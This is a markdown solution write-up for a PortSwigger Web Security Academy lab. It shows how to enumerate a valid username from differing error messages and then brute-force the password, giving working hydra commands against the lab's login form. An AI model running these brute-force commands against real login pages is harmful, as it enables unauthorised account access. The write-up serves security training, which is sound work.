## APPRENTICE

<details>
<summary>

### Lab: [Username enumeration via different responses](https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses)

</summary>

***This lab is vulnerable to username enumeration and password brute-force attacks. It has an account with a predictable username and password, which can be found in the following wordlists:***

- ***[Candidate usernames](https://portswigger.net/web-security/authentication/auth-lab-usernames)***
- ***[Candidate passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords)***

***To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.***

- Solution

    1. Browse to the *login* page and sumbit an invalid username and password.

    2. Observe the page response and notice *"Invalid username"*.
    
    3. Find out the username.
        ```sh
        hydra -V -I -L usernames.txt -p *invalid* uuid.web-security-academy.net https-post-form "/login:username=^USER^&password=*invalid*:Invalid username" 
        ```

    4. Sumbit an invalid password, with the valid username.

    5. Observe the page response and notice *"Invalid password"*.

    6. Find out the password.
        ```sh
        hydra -V -I -l *valid* -P passwords.txt uuid.web-security-academy.net https-post-form "/login:username=*valid*&password=^PASS^:Incorrect password" 
        ```
    7. Boom

- Note
    > Using `hydra` can be tricky to use. *View-source* `⌘ ⌥ U` when using `hydra`. <br>
    > For example is the method *http* or *https*, is the type of the input *user* or *username*?

</details>
